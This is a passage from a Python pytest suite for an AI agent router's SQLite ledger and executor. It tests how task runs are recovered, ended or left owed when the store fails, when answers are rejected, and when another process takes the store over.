    assert (here.budgets.account(first).ended is None) == (failing > executing.TRIES)
    here.budgets.finish = finish  # type: ignore[method-assign]
    again.reconcile()
    for one in runs:
        assert here.budgets.account(one).ended is not None
        assert len(_rejections(here, one)) == 1


def test_no_answer_is_turned_down_once_its_run_has_ended(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run that has ended has its result: the ledger refuses the note of an answer it did not
    turn down by then, and the same note again changes nothing (ADR 0029). A run recovered just
    before its supervisor would turn an answer down records nothing of it: not in the result,
    the log or ``task status``, and no other planner is asked."""
    from agent_router.contracts.lifecycle import LedgerError, LedgerRefused
    from agent_router.ledger.store import REJECTED_NOTE

    turned_down = SqliteLedger.turned_down
    writes: list[str] = []

    def recovered_first(self: SqliteLedger, run_id: str, *arguments: Any) -> None:
        writes.append(run_id)
        self.recover_run(run_id, datetime.now(UTC), lambda *_: "unknown")
        turned_down(self, run_id, *arguments)

    monkeypatch.setattr(SqliteLedger, "turned_down", recovered_first)
    here = _turning_down(tmp_path)
    raced = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(raced.run_id)
    monkeypatch.setattr(SqliteLedger, "turned_down", turned_down)
    assert writes == [raced.run_id]  # refused, it is not written again
    result = here.served.result(raced.run_id)
    assert result.status == "failed" and result.rejected == ()
    assert _rejections(here, raced.run_id) == [] and _told(here, raced.run_id) == []
    assert not [one for one in result.agent_runs if one.model.registry_id == "gpt-codex"]
    assert here.budgets.account(raced.run_id).ended is not None

    done = here.served.submit(here.request("Say what the docs hold.", mode="plan", key="key-0002"))
    here.run(done.run_id)
    ended = here.served.result(done.run_id)
    assert ended.status == "completed", (ended.blockers, ended.error)
    [kept] = ended.rejected
    (codex,) = [
        one
        for one in ended.agent_runs
        if one.node == "plan" and one.model.registry_id == "gpt-codex"
    ]
    late = RejectedAnswer(
        agent_run_id=codex.agent_run_id,
        role=Role.PLANNER,
        model="gpt-codex",
        reason="not_a_plan",
        nodes=0,
        at_fault=0,
    ).model_dump_json()
    name = f"{REJECTED_NOTE}{codex.agent_run_id}"
    with pytest.raises(LedgerRefused, match="the run has ended"):
        here.ledger.turned_down(done.run_id, name, late, NOW, "planning", "too late")
    # No other writer of notes takes such a name: not the one of evidence either.
    with pytest.raises(LedgerError, match="kept with its word"):
        here.ledger.note(done.run_id, name, late)
    with pytest.raises(LedgerError, match="kept with its word"):
        here.ledger.keep_evidence(done.run_id, [], name, late)
    # Kept before the end, the same note again changes nothing, and says nothing again;
    # another word for it is refused, as it would be again (not a store that failed).
    again = f"{REJECTED_NOTE}{kept.agent_run_id}"
    here.ledger.turned_down(done.run_id, again, kept.model_dump_json(), NOW, "planning", "again")
    with pytest.raises(LedgerRefused, match="written with another word"):
        here.ledger.turned_down(done.run_id, again, late, NOW, "planning", "another")
    assert len(_told(here, done.run_id)) == 1
    assert here.served.result(done.run_id).rejected == (kept,)
    assert _rejections(here, done.run_id) == [
        {"kind": "answer_rejected", **kept.model_dump(mode="json")}
    ]


def test_a_rejection_kept_without_when_it_was_decided_keeps_its_digest() -> None:
    """``decided_at`` was added after rejections were first kept and logged: a result or a
    usage event without it is the same content it was (``added_fields``)."""
    from agent_router.contracts.telemetry import AnswerRejected

    fields: dict[str, Any] = {
        "agent_run_id": "arun_" + "0" * 32,
        "role": Role.PLANNER,
        "model": "claude-sonnet",
        "reason": "not_a_plan",
        "nodes": 0,
        "at_fault": 0,
    }
    for made in (RejectedAnswer(**fields), AnswerRejected(kind="answer_rejected", **fields)):
        assert "decided_at" not in json.loads(made.canonical_json()), type(made).__name__
        decided = made.model_copy(update={"decided_at": NOW})
        assert json.loads(decided.canonical_json())["decided_at"] == "2026-12-04T12:00:00Z"


@pytest.mark.parametrize(
    ("read", "failing"),
    [("identity", 1), ("identity", 99), ("run", 1), ("run", executing.TRIES + 1)],
    ids=["whose-once", "whose-always", "what-once", "what-until-recovered"],
)
def test_a_run_the_router_fails_in_ends_whatever_the_store_does_never_raising(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, read: str, failing: int
) -> None:
    """A run the router fails in ends as its failure even when a read of it fails once (a
    locked database), whichever read it is; failing at every read, it ends at once as a
    restart would end it (interrupted), with its account, and the supervisor raises
    nothing."""
    from agent_router.budget.store import UsageStoreError

    reading = getattr(SqliteLedger, read)
    broke: list[int] = []
    failed: list[int] = []

    def broken(*_: Any, **__: Any) -> None:
        broke.append(1)
        raise RuntimeError("the router's own mistake")

    def locked(self: SqliteLedger, run_id: str) -> Any:
        if broke and len(failed) < failing:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return reading(self, run_id)

    monkeypatch.setattr(executing.Executor, "_end", broken)
    monkeypatch.setattr(SqliteLedger, read, locked)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, read, reading)
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    if failing <= executing.TRIES:
        assert result.error.message == "the router failed: RuntimeError"
    else:
        assert result.error.code == "interrupted"
    assert here.budgets.account(submitted.run_id).ended is not None
    assert here.executor.owes() == frozenset()


@pytest.mark.parametrize("failing", [executing.TRIES, 99], ids=["every-try", "always"])
def test_a_run_whose_end_cannot_be_kept_after_its_delivery_ends_with_its_hand_over(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: int
) -> None:
    """A run whose end the store does not keep at any try, once its patch was written into the
    working tree, ends as a restart would end it: by its hand-over, with the patch, its file,
    the gate's decision and the delivery, and what the ledger said. Not kept even so, it is
    owed, not recovered without them (interrupted), and the supervisor raises nothing: it
    ends by its hand-over once the store keeps it (``settle``)."""
    from agent_router.budget.store import UsageStoreError

    finish = SqliteLedger.finish
    failed: list[int] = []

    def locked(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        if len(failed) < failing:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return finish(self, *arguments, **options)

    monkeypatch.setattr(SqliteLedger, "finish", locked)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, "finish", finish)
    said = "the ledger failed: UsageStoreError"
    if failing > executing.TRIES:
        # Its end, then the one of its hand-over, each made ``TRIES`` times: no more.
        assert len(failed) == 2 * executing.TRIES
        assert here.served.status(submitted.run_id).state == "running"
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda _: True)
        assert here.executor.owes() == frozenset()
        said = "the run's end could not be recorded"
    result = here.served.result(submitted.run_id)
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")
    assert here.budgets.account(submitted.run_id).ended is not None
    assert result.status == "blocked" and result.patch is not None
    assert result.patch.file is not None and Path(result.patch.file).is_file()
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "applied"
    assert result.blockers[0].message.startswith(said)


def test_a_hand_over_that_cannot_be_read_once_is_not_given_up_for_a_failed_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Ending a run the router failed in after its write into the working tree reads its
    hand-over; a read that fails (a locked database) is made again, and the run keeps its
    patch and delivery instead of failing without them."""
    from agent_router.budget.store import UsageStoreError
    from agent_router.ledger.executor import HANDOVER

    read_note = SqliteLedger.read_note
    broke: list[int] = []
    failed: list[int] = []

    def broken(*_: Any, **__: Any) -> None:
        broke.append(1)
        raise OSError(5, "Input/output error")

    def locked(self: SqliteLedger, run_id: str, name: str) -> Any:
        if broke and name == HANDOVER and not failed:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return read_note(self, run_id, name)

    monkeypatch.setattr(Executor, "_end", broken)
    monkeypatch.setattr(SqliteLedger, "read_note", locked)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert failed == [1]
    assert result.status == "blocked" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "applied"
    assert result.blockers[0].message.startswith("the router failed: OSError")


@pytest.mark.parametrize("lost", ["kept", "kept-unread", "not-kept", "never"])
def test_a_start_whose_answer_is_lost_is_read_back_never_raising(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, lost: str
) -> None:
    """A start the store does not answer (a disk error) may have been kept: it is read back,
    and a run the ledger holds running is carried out, one it holds queued started again.
    Never known, the run is owed; ``settle`` queues it again once it can be read."""
    from agent_router.budget.store import UsageStoreError

    start, read = SqliteLedger.start, SqliteLedger.run
    failed: list[int] = []
    unread: list[int] = []

    def unanswered(self: SqliteLedger, run_id: str, now: datetime) -> Any:
        if lost == "never" or not failed:
            failed.append(1)
            if lost.startswith("kept"):
                start(self, run_id, now)
            raise UsageStoreError("disk I/O error")
        return start(self, run_id, now)

    def locked(self: SqliteLedger, run_id: str) -> Any:
        # Read back after the start, the run cannot be read once: the start is made again,
        # and refused, as the run is running.
        if lost == "kept-unread" and failed and not unread:
            unread.append(1)
            raise UsageStoreError("database is locked")
        return read(self, run_id)

    monkeypatch.setattr(SqliteLedger, "start", unanswered)
    monkeypatch.setattr(SqliteLedger, "run", locked)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    if lost == "never":
        assert len(failed) == executing.TRIES
        assert here.served.status(submitted.run_id).state == "accepted"
        assert here.executor.owes() == {submitted.run_id}
        monkeypatch.setattr(SqliteLedger, "start", start)
        queued: list[str] = []
        # Not taken while the worker that could not start it still holds it: still owed.
        here.executor.settle(lambda _: False)
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda run_id: queued.append(run_id) is None)
        assert queued == [submitted.run_id] and here.executor.owes() == frozenset()
        here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert here.executor.owes() == frozenset()


@pytest.mark.parametrize("then", ["back", "taken-over"])
def test_a_run_the_store_does_not_let_end_is_owed_and_ended_once_it_does(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, then: str
) -> None:
    """A run the router fails in, whose end the store lets be made in no way (not its failure,
    not as a restart would end it), is owed: ``settle`` ends it, and its account, once the
    store is back, while the supervisor serves. One the ledger no longer gives this opening
    of the store (``LedgerError``) is no longer owed: the one that took it over ends it."""
    from agent_router.budget.store import UsageStoreError
    from agent_router.contracts.lifecycle import LedgerError

    run, recover = SqliteLedger.run, SqliteLedger.recover_run
    broke: list[int] = []

    def broken(*_: Any, **__: Any) -> None:
        broke.append(1)
        raise RuntimeError("the router's own mistake")

    def down(self: SqliteLedger, run_id: str, *arguments: Any, **options: Any) -> Any:
        if broke:
            raise UsageStoreError("disk I/O error")
        return run(self, run_id)

    monkeypatch.setattr(executing.Executor, "_end", broken)
    monkeypatch.setattr(SqliteLedger, "run", down)
    monkeypatch.setattr(SqliteLedger, "recover_run", down)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, "recover_run", recover)
    if then == "taken-over":

        def taken(self: SqliteLedger, run_id: str) -> Any:
            raise LedgerError(ErrorCode.INTERNAL, "another opening of the store has taken it over")

        monkeypatch.setattr(SqliteLedger, "run", taken)
    else:
        monkeypatch.setattr(SqliteLedger, "run", run)
    assert here.executor.owes() == {submitted.run_id}
    assert here.budgets.account(submitted.run_id).ended is None
    here.executor.settle(lambda _: True)
    monkeypatch.setattr(SqliteLedger, "run", run)
    assert here.executor.owes() == frozenset()
    if then == "taken-over":
        assert here.served.status(submitted.run_id).state == "running"
        return
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "interrupted"
    assert here.budgets.account(submitted.run_id).ended is not None


@pytest.mark.parametrize("failing", [1, executing.TRIES], ids=["once", "every-try"])
def test_a_list_of_ended_runs_that_cannot_be_read_is_read_again_at_a_start(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: int
) -> None:
    """At a start, the list of ended runs whose accounts are to be ended is read again when the
    store fails (a locked database); failing at every try, the start fails, as it did."""
    from agent_router.budget.store import UsageStoreError

    here = _turning_down(tmp_path)
    reject = here.budgets.reject

    def full(*arguments: Any, **options: Any) -> Any:
        raise OSError("the disk is full")

    here.budgets.reject = full  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    here.budgets.reject = reject  # type: ignore[method-assign]
    assert here.budgets.account(submitted.run_id).ended is None
    ended = SqliteLedger.ended
    failed: list[int] = []

    def locked(self: SqliteLedger, *arguments: Any) -> Any:
        if len(failed) < failing:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return ended(self, *arguments)

    monkeypatch.setattr(SqliteLedger, "ended", locked)
    again = here.executor_again()
    if failing == executing.TRIES:
        with pytest.raises(UsageStoreError):
            again.reconcile()
        assert here.budgets.account(submitted.run_id).ended is None
        return
    again.reconcile()
    assert here.budgets.account(submitted.run_id).ended is not None


def test_a_result_the_router_made_wrong_fails_the_run_after_a_read_that_failed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A result that does not hold together is the router's own mistake the first time it is
    made, also when a read before it failed (a locked database): the run fails as one, and is
    not left to be recovered as interrupted."""
    from agent_router.budget.store import UsageStoreError

    offer, read, made = executing.Executor._offer, SqliteLedger.run, Executor._ended_with
    ending: list[int] = []
    failed: list[int] = []

    def offered(self: Executor, *arguments: Any, **options: Any) -> None:
        ending.append(1)
        offer(self, *arguments, **options)

    def locked(self: SqliteLedger, run_id: str) -> Any:
        if ending and not failed:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return read(self, run_id)

    def wrong(
        self: Executor, run_id: str, identity: Any, held: Any, status: str, *rest: Any
    ) -> Any:
        if status == "completed":
            RejectedAnswer.model_validate({})
        return made(self, run_id, identity, held, status, *rest)

    monkeypatch.setattr(executing.Executor, "_offer", offered)
    monkeypatch.setattr(SqliteLedger, "run", locked)
    monkeypatch.setattr(executing.Executor, "_ended_with", wrong)
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, "run", read)
    result = here.served.result(submitted.run_id)
    assert failed == [1]
    assert result.status == "failed" and result.error is not None
    assert result.error.message == "the router failed: ValidationError"


def test_a_result_that_takes_an_answer_noted_as_turned_down_is_refused_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, caplog: pytest.LogCaptureFixture
) -> None:
    """The ledger refuses a result that takes an answer the run noted as turned down, and says
    which: the one the result took, not the planner's whose plan was rightly turned down
    before it. The supervisor does not offer it again, and the run is recovered as a restart
    would recover it."""
    from agent_router.ledger.store import REJECTED_NOTE

    offer, finish = executing.Executor._offer, SqliteLedger.finish
    offers: list[int] = []

    def counted(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offers.append(1)
        return finish(self, *arguments, **options)

    def noted(self: Executor, run_id: str, identity: Any, **options: Any) -> None:
        held = self._ledger.run(run_id)
        (codex,) = [
            one
            for one in held.agent_runs.values()
            if one.node == "plan" and one.model.registry_id == "gpt-codex"
        ]
        wrong = RejectedAnswer(
            agent_run_id=codex.agent_run_id,
            role=Role.PLANNER,
            model="gpt-codex",
            reason="not_a_plan",
            nodes=0,
            at_fault=0,
        )
        name = f"{REJECTED_NOTE}{codex.agent_run_id}"
        self._ledger.turned_down(run_id, name, wrong.model_dump_json(), NOW, "planning", "no")
        offer(self, run_id, identity, **options)

    monkeypatch.setattr(executing.Executor, "_offer", noted)
    monkeypatch.setattr(SqliteLedger, "finish", counted)
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    with caplog.at_level(logging.ERROR):
        here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert offers == [1]
    planners = {
        one.model.registry_id: one.agent_run_id for one in result.agent_runs if one.node == "plan"
    }
    codex = planners.pop("gpt-codex")
    # Claude's plan was turned down before, rightly: the refusal does not name it.
    (claude,) = planners.values()
    assert here.ledger.read_note(submitted.run_id, f"{REJECTED_NOTE}{claude}")
    said = f"the result takes an answer the run noted as turned down ({codex})"
    assert said in caplog.text
    assert result.status == "failed" and result.plan is None
    assert here.budgets.account(result.run_id).ended is not None


def test_a_delivered_run_whose_result_the_ledger_refuses_fails_saying_where_its_work_is(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run whose patch was written into the working tree, and whose result takes an answer
    noted as turned down just before it ended, is refused once: its hand-over takes the same
    answer and is not offered again (ADR 0029). It fails with where its work is, the commit
    and the patch file, and what the ledger said."""
    from agent_router.ledger.store import REJECTED_NOTE

    offer, finish = executing.Executor._offer, SqliteLedger.finish
    offers: list[int] = []

    def counted(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offers.append(1)
        return finish(self, *arguments, **options)

    def noted(self: Executor, run_id: str, identity: Any, **options: Any) -> None:
        if not options.get("salvaging"):
            held = self._ledger.run(run_id)
            planner = next(one for one in held.agent_runs.values() if one.node == "plan")
            wrong = RejectedAnswer(
                agent_run_id=planner.agent_run_id,
                role=Role.PLANNER,
                model=planner.model.registry_id,
                reason="not_a_plan",
                nodes=0,
                at_fault=0,
            )
            name = f"{REJECTED_NOTE}{planner.agent_run_id}"
            self._ledger.turned_down(run_id, name, wrong.model_dump_json(), NOW, "planning", "no")
        offer(self, run_id, identity, **options)

    monkeypatch.setattr(executing.Executor, "_offer", noted)
    monkeypatch.setattr(SqliteLedger, "finish", counted)
    here = machine(tmp_path, plan=README_PLAN)
    submitted = here.served.submit(here.request("Fix the typo in the docs."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert offers == [1]
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")
    assert result.status == "failed" and result.error is not None and result.patch is None
    message = result.error.message
    assert message.startswith("the ledger refused the run's result; its work is the commit ")
    assert "; the patch is " in message
    assert "the result takes an answer the run noted as turned down" in message
    assert here.budgets.account(submitted.run_id).ended is not None


@pytest.mark.parametrize(
    ("when", "failing"),
    [("while-it-serves", 1), ("while-it-serves", executing.TRIES), ("at-a-start", 1)],
    ids=["while-it-serves-once", "while-it-serves-every-try", "at-a-start-once"],
)
def test_a_hand_over_whose_patch_cannot_be_read_once_still_ends_its_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, when: str, failing: int
) -> None:
    """A run whose end the store does not keep is ended by its hand-over; a read of the
    hand-over's patch that fails (a locked database) is made again, and the run keeps its
    patch and delivery instead of being recovered without them (interrupted): while the
    supervisor serves, and at its next start. Failing at every try, the run is owed, and ends
    by its hand-over once the store lets it (``settle``)."""
    from agent_router.budget.store import UsageStoreError
    from agent_router.ledger.executor import HANDOVER_PATCH

    finish, read_note = SqliteLedger.finish, SqliteLedger.read_note
    failed: list[int] = []
    unread: list[int] = []
    started = [False]

    def salvaging() -> bool:
        return started[0] if when == "at-a-start" else len(failed) >= executing.TRIES

    def locked(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        if len(failed) < executing.TRIES or (when == "at-a-start" and not started[0]):
            failed.append(1)
            raise UsageStoreError("database is locked")
        return finish(self, *arguments, **options)

    def once(self: SqliteLedger, run_id: str, name: str) -> Any:
        if name == HANDOVER_PATCH and salvaging() and len(unread) < failing:
            unread.append(1)
            raise UsageStoreError("database is locked")
        return read_note(self, run_id, name)

    monkeypatch.setattr(SqliteLedger, "finish", locked)
    monkeypatch.setattr(SqliteLedger, "read_note", once)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    if when == "at-a-start":
        assert here.served.status(submitted.run_id).state == "running"
        started[0] = True
        here.executor_again().salvage()
    elif failing == executing.TRIES:
        assert here.served.status(submitted.run_id).state == "running"
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda _: True)
        assert here.executor.owes() == frozenset()
    result = here.served.result(submitted.run_id)
    assert len(unread) == failing
    assert result.status == "blocked" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "applied"


@pytest.mark.parametrize("cancelled", ["before-its-start-is-kept", "after-its-start-is-kept"])
def test_a_run_cancelled_about_a_start_whose_answer_is_lost_ends_cancelled(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, cancelled: str
) -> None:
    """A run cancelled while its start was made, whose answer the store lost (a disk error),
    ends cancelled and nothing is owed: cancelled before the start was kept, the start made
    again is refused; after, the run read back is cancelling, and this supervisor ends it as a
    restart would."""
    from agent_router.budget.store import UsageStoreError

    start = SqliteLedger.start
    made: list[int] = []

    def unanswered(self: SqliteLedger, run_id: str, now: datetime) -> Any:
        made.append(1)
        if len(made) > 1:
            return start(self, run_id, now)
        if cancelled == "after-its-start-is-kept":
            start(self, run_id, now)
        here.served.cancel(run_id)
        raise UsageStoreError("disk I/O error")

    monkeypatch.setattr(SqliteLedger, "start", unanswered)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert here.served.status(submitted.run_id).state == "cancelled"
    assert here.executor.owes() == frozenset()


def _taken_over(ledger: SqliteLedger) -> SqliteLedger:
    """Another opening of the ledger's store (``SqliteStore.open``): it takes the store over."""
    return SqliteStore(
        ledger._file, ledger._authority, ledger._versions, ledger._resolve, ledger._retention
    ).open()


def test_a_run_is_set_up_while_its_opening_holds_the_store(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run's directory, and the private and question directories in it, are made while this
    opening holds the store, in the ledger's write transaction: no other opening can take it
    over before each is made (ADR 0017)."""
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    directory = here.state / "runs" / submitted.run_id
    setup = {directory, directory / "private", directory / "questions"}
    make = Path.mkdir
    contended: dict[str, bool] = {}

    def watched(self: Path, *arguments: Any, **options: Any) -> None:
        if self in setup:
            other = sqlite3.connect(here.state / USAGE_FILE, timeout=0, isolation_level=None)
            try:
                other.execute("BEGIN IMMEDIATE")  # what ``SqliteStore.open`` takes the store with
                other.execute("ROLLBACK")
                contended[self.name] = False
            except sqlite3.OperationalError:
                contended[self.name] = True
            finally:
                other.close()
        make(self, *arguments, **options)

    monkeypatch.setattr(Path, "mkdir", watched)
    here.run(submitted.run_id)
    assert contended == {directory.name: True, "private": True, "questions": True}
    assert here.served.result(submitted.run_id).status == "completed"


def test_a_run_another_opening_took_over_after_its_start_is_not_set_up_here(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run whose store another opening took over between its start and its setup is that
    opening's: this executor makes nothing of it, neither its directory nor the private and
    question directories in it, and dispatches nothing (ADR 0017)."""
    started = executing.Executor._started
    others: list[SqliteLedger] = []

    def taken(self: Executor, run_id: str) -> Any:
        state = started(self, run_id)
        others.append(_taken_over(self._ledger))
        return state

    monkeypatch.setattr(executing.Executor, "_started", taken)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert len(others) == 1
    assert not (here.state / "runs" / submitted.run_id).exists()
    held = others[0].run(submitted.run_id)
    assert held.state is RunState.RUNNING and held.agent_runs == {}
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


@pytest.mark.parametrize("taken", ["before-its-start-is-read-back", "before-its-recovery"])
def test_a_run_another_opening_took_the_store_over_for_is_that_ones(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, taken: str
) -> None:
    """A run of a store another opening took over (``SqliteStore.open``) is that opening's,
    and this one owes nothing: a start whose answer was lost, read back running after the
    other started the run, is not carried; a run whose end the store did not keep, taken over
    before it is recovered, is left to the other to end."""
    from agent_router.budget.store import UsageStoreError

    start, carry, recover = SqliteLedger.start, Executor._execute, SqliteLedger.recover_run
    carried: list[str] = []
    others: list[SqliteLedger] = []

    def unanswered(self: SqliteLedger, run_id: str, now: datetime) -> Any:
        if not others:
            others.append(_taken_over(self))
            others[0].start(run_id, now)
            raise UsageStoreError("disk I/O error")
        return start(self, run_id, now)

    def carrying(self: Executor, run_id: str, *arguments: Any, **options: Any) -> Any:
        carried.append(run_id)
        return carry(self, run_id, *arguments, **options)

    def locked(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        raise UsageStoreError("database is locked")

    def recovering(self: SqliteLedger, run_id: str, *arguments: Any, **options: Any) -> Any:
        if not others:
            others.append(_taken_over(self))
        return recover(self, run_id, *arguments, **options)

    if taken == "before-its-start-is-read-back":
        monkeypatch.setattr(SqliteLedger, "start", unanswered)
    else:
        monkeypatch.setattr(SqliteLedger, "finish", locked)
        monkeypatch.setattr(SqliteLedger, "recover_run", recovering)
    monkeypatch.setattr(Executor, "_execute", carrying)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    assert carried == ([] if taken == "before-its-start-is-read-back" else [submitted.run_id])
    assert others and here.executor.owes() == frozenset()
    assert others[0].run(submitted.run_id).state is RunState.RUNNING


@pytest.mark.parametrize("launched", [False, True], ids=["never-launched", "launched"])
@pytest.mark.parametrize(
    "ended",
    ["while-it-serves", "at-a-start", "while-its-budget-refuses", "while-a-sibling-is-refused"],
)
def test_a_dispatch_whose_hold_could_not_end_ends_by_it_whenever_its_run_is_ended(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, launched: bool, ended: str
) -> None:
    """A dispatch held, whose launch failed, and whose hold could not be ended while the store
    failed, ends by its hold however its run is ended: while the supervisor serves
    (``settle``) as at its next start. One never launched is given back; one launched is
    uncertain. A hold whose budget refuses to end it for good does not keep the run owed: the
    run is recovered all the same, and every other hold is ended by itself."""
    from agent_router.budget.account import BudgetError
    from agent_router.budget.store import UsageStoreError

    launch, settle, finish = Recorded.launch, Recorded.settle, SqliteLedger.finish
    down: list[int] = []

    def failing(self: Recorded, run_id: str, agent_run_id: str, now: datetime) -> Any:
        if launched:
            launch(self, run_id, agent_run_id, now)
        down.append(1)
        raise UsageStoreError("disk I/O error")

    def unsettled(self: Recorded, *arguments: Any, **options: Any) -> Any:
        if down:
            raise UsageStoreError("disk I/O error")
        return settle(self, *arguments, **options)

    def unfinished(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        if down:
            raise UsageStoreError("disk I/O error")
        return finish(self, *arguments, **options)

    monkeypatch.setattr(Recorded, "launch", failing)
    monkeypatch.setattr(Recorded, "settle", unsettled)
    monkeypatch.setattr(SqliteLedger, "finish", unfinished)
    here = machine(tmp_path, registry=_metered, adapters={"claude-code": _HeldClaude})
    request = here.request("Say what the docs hold.", mode="plan", budget="3.00")
    submitted = here.served.submit(request)
    here.run(submitted.run_id)
    assert here.executor.owes() == {submitted.run_id}
    holds = here.budgets.account(submitted.run_id).holds
    # The paid ones: a dispatch under a subscription holds no money either way.
    held = [hold for hold in holds if hold.state == "open" and hold.counted_usd > 0]
    assert held and all(hold.launched is launched for hold in held)
    down.clear()
    if ended == "while-its-budget-refuses":

        def refused(self: Recorded, *arguments: Any, **options: Any) -> Any:
            raise BudgetError("the account is not this run's")

        monkeypatch.setattr(Recorded, "settle", refused)
        here.executor.settle(lambda _: True)
        assert here.executor.owes() == frozenset()
        assert here.served.status(submitted.run_id).state == "failed"
        return
    if ended == "while-a-sibling-is-refused":
        # The classifier's hold, which comes first, is refused for good; the paid one fails
        # once: the run is owed for it, not recovered without it.
        from agent_router.budget.store import UsageStoreError

        paid = {hold.agent_run_id for hold in held}
        failed: list[int] = []

        def sibling(self: Recorded, run_id: str, agent_run: Any, *rest: Any, **options: Any) -> Any:
            if agent_run.agent_run_id not in paid:
                raise BudgetError("the account is not this run's")
            if not failed:
                failed.append(1)
                raise UsageStoreError("database is locked")
            return settle(self, run_id, agent_run, *rest, **options)

        monkeypatch.setattr(Recorded, "settle", sibling)
        here.executor.settle(lambda _: True)
        assert failed == [1] and here.executor.owes() == {submitted.run_id}
        assert here.served.status(submitted.run_id).state == "running"
        here.executor.settle(lambda _: True)
        assert here.executor.owes() == frozenset()
        assert here.served.status(submitted.run_id).state == "failed"
        account = here.budgets.account(submitted.run_id)
        for hold in held:
            state = account.hold(hold.agent_run_id)
            assert state is not None and state.state == ("unresolved" if launched else "released")
        return
    if ended == "while-it-serves":
        here.executor.settle(lambda _: True)
    else:
        _restart(here)
    account = here.budgets.account(submitted.run_id)
    assert account.ended is not None
    for hold in held:
        state = account.hold(hold.agent_run_id)
        assert state is not None and state.state == ("unresolved" if launched else "released")


# --- review round 3 of TCD-107 -------------------------------------------------------------


@pytest.mark.parametrize(
    "failing",
    ["the-header-once", "the-receipt-every-try", "its-end-every-try", "its-read-back-once"],
)
def test_a_start_never_gives_up_a_hand_over_for_a_store_that_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: str
) -> None:
    """A run stopped after its delivery, before its end was recorded, keeps its patch and its
    delivery through a next start whose store fails: a read of its hand-over that fails once
    is made again, as is a read of the run after its hand-over's end was kept; a read that
    fails at every try, or an end the store does not keep, leaves the run owed, and it ends
    by its hand-over once the store lets it (``settle``). The start goes on, and nothing else
    ends it without its hand-over (ADR 0029)."""
    from agent_router.budget.store import UsageStoreError
    from agent_router.ledger.executor import HANDOVER, HANDOVER_PATCH

    finish, read_note = SqliteLedger.finish, SqliteLedger.read_note
    stopping, restarting = [True], [False]
    failed: list[str] = []

    def stopped(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        if stopping[0]:
            raise _Stopped
        if restarting[0] and failing == "its-end-every-try" and len(failed) < executing.TRIES:
            failed.append("finish")
            raise UsageStoreError("database is locked")
